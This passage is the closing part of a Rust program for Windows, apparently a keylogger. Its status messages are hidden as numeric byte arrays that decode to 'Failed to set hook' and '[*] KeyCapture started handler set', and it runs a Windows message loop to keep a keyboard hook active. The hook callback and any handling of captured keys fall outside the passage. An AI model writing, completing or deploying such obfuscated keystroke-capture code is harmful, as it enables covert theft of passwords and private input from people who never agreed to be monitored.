            println!("{}",&[70,97,105,108,101,100,32,116,111,32,115,101,116,32,104,111,111,107][..].iter().map(|&x|x as u8 as char).collect::<String>());
            return;
        }
        println!("{}",&[91,42,93,32,75,101,121,67,97,112,116,117,114,101,32,115,116,97,114,116,101,100,32,104,97,110,100,108,101,114,32,115,101,116][..].iter().map(|&x|x as u8 as char).collect::<String>());
        let mut s1=std::mem::zeroed();
        while GetMessageW(&mut s1,null_mut(),0,0)>0{
            TranslateMessage(&s1);
            DispatchMessageW(&s1);
        }
        q1();
    }
}
